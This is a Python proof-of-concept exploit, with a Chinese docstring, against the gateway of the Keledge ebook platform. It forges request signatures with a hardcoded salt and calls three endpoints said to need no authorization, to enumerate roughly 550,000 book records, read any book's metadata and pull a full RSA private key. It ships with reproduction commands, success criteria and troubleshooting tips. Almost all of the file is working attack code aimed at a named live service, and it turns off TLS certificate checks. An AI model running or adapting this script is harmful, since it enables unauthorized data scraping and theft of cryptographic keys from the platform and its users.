#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
可知平台（keledge）Gateway transfer 前缀三个未授权接口（Search / Detail / rsa-create）
=====================================================================================
- /Content/Search : 未授权枚举全量图书元数据（约 55 万条：ISBN/作者/DefaultFileId/AqrId/ExternalId）
- /Content/Detail: 未授权读取任意图书完整元数据
- /rsa/create    : 未授权返回完整 RSA 私钥（可解密/伪造 devicekey）

前置条件
  - 目标网关: https://gateway.keledge.com/transfer
  - 无需任何真实账号/AccessToken/DeviceToken（可留空或伪造）
  - 签名算法（与条目 id 508「签名伪造」一致）:
      Token = sha1( 按 key 小写排序后 "k=v" 直接拼接（无分隔符） + 硬编码盐 )
      盐 SALT = OI2W_YeeUw%OHutldsad1xae1 ; AppId = 7 固定（均来自公开前端静态资源）

复现命令
  python3 gw.py /Content/Search '{"query":{"Title":"自然语言处理"},"cp":1,"ps":1}'   # 枚举图书元数据
  python3 gw.py /rsa/create                                                        # 取 RSA 私钥
  python3 gw.py /Content/Detail '{"Id":1487745644964614144}'                       # 读任意图书完整元数据

命中判据
  - HTTP 200 + body 含 "Success":true + 真实 Data
  - Search: Data.RecordCount + Data.ItemList[]（Title/Author/Id/Isbn）
  - rsa/create: Data.PublicKeyPemStr + Data.PrivateKeyPemStr（-----BEGIN RSA PRIVATE KEY-----）

失败常见原因
  - Token 算错 → Code:11 "api接口签名错误"：检查是否用 "&" 连接 k=v（必须无分隔符直拼）、
    排序是否按 key.lower()、盐值/AppId/timestamp 是否抄错
  - query/Id 未 URL 编码（中文与 JSON 必须 urlencode）
  - POST 接口签名参数+业务参数全放 form body；若放 query 会报 Code:14 "AppId不能小于等于0"
"""
import hashlib, sys, uuid, urllib.parse, urllib.request, ssl, json

SALT = 'OI2W_YeeUw%OHutldsad1xae1'      # 硬编码公开盐
BASE = 'https://gateway.keledge.com/transfer'
APP_ID = 7


def forge(params):
    concat = ''.join(f'{k}={params[k]}' for k in sorted(params.keys(), key=lambda k: k.lower()))
    return hashlib.sha1((concat + SALT).encode('utf-8')).hexdigest()


def base_params(api):
    return {
        'AccessToken': '', 'DeviceToken': '',
        'ApiName': api, 'BridgePlatformName': 'kezhi_web',
        'random': '0.00349', 'nonce': str(uuid.uuid4()),
        'AppId': APP_ID,
        'timestamp': '2026-11-11 08:00:00',   # YYYY-MM-DD HH:MM:SS
        'apiversion': '1.0', 'appversion': '1.9.0',
    }


def call(api, method='GET', extra=None):
    p = base_params(api)
    if extra:
        p.update(extra)
    p['Token'] = forge(p)
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    url = BASE + api
    data = None
    if method == 'GET':
        url += '?' + urllib.parse.urlencode(p)
    else:
        data = urllib.parse.urlencode(p).encode()
    req = urllib.request.Request(url, data=data,
                                 headers={'User-Agent': 'Mozilla/5.0',
                                          'Content-Type': 'application/x-www-form-urlencoded'})
    r = urllib.request.urlopen(req, timeout=30, context=ctx)
    return r.status, r.read().decode('utf-8', 'replace')


def main():
    api = sys.argv[1]
    extra = {}
    if len(sys.argv) > 2:
        raw = json.loads(sys.argv[2])
        # Search: query 值为 JSON 字符串；cp/ps 为页码
        if 'query' in raw:
            extra['query'] = json.dumps(raw['query'], ensure_ascii=False)
            extra['cp'] = str(raw.get('cp', 1))
            extra['ps'] = str(raw.get('ps', 1))
        else:
            extra = {k: str(v) for k, v in raw.items()}
    method = 'POST' if api in ('/Content/Search', '/rsa/create') else 'GET'
    s, b = call(api, method, extra)
    print(f'[{s}] {api}\n{b[:3000]}')


if __name__ == '__main__':
    main()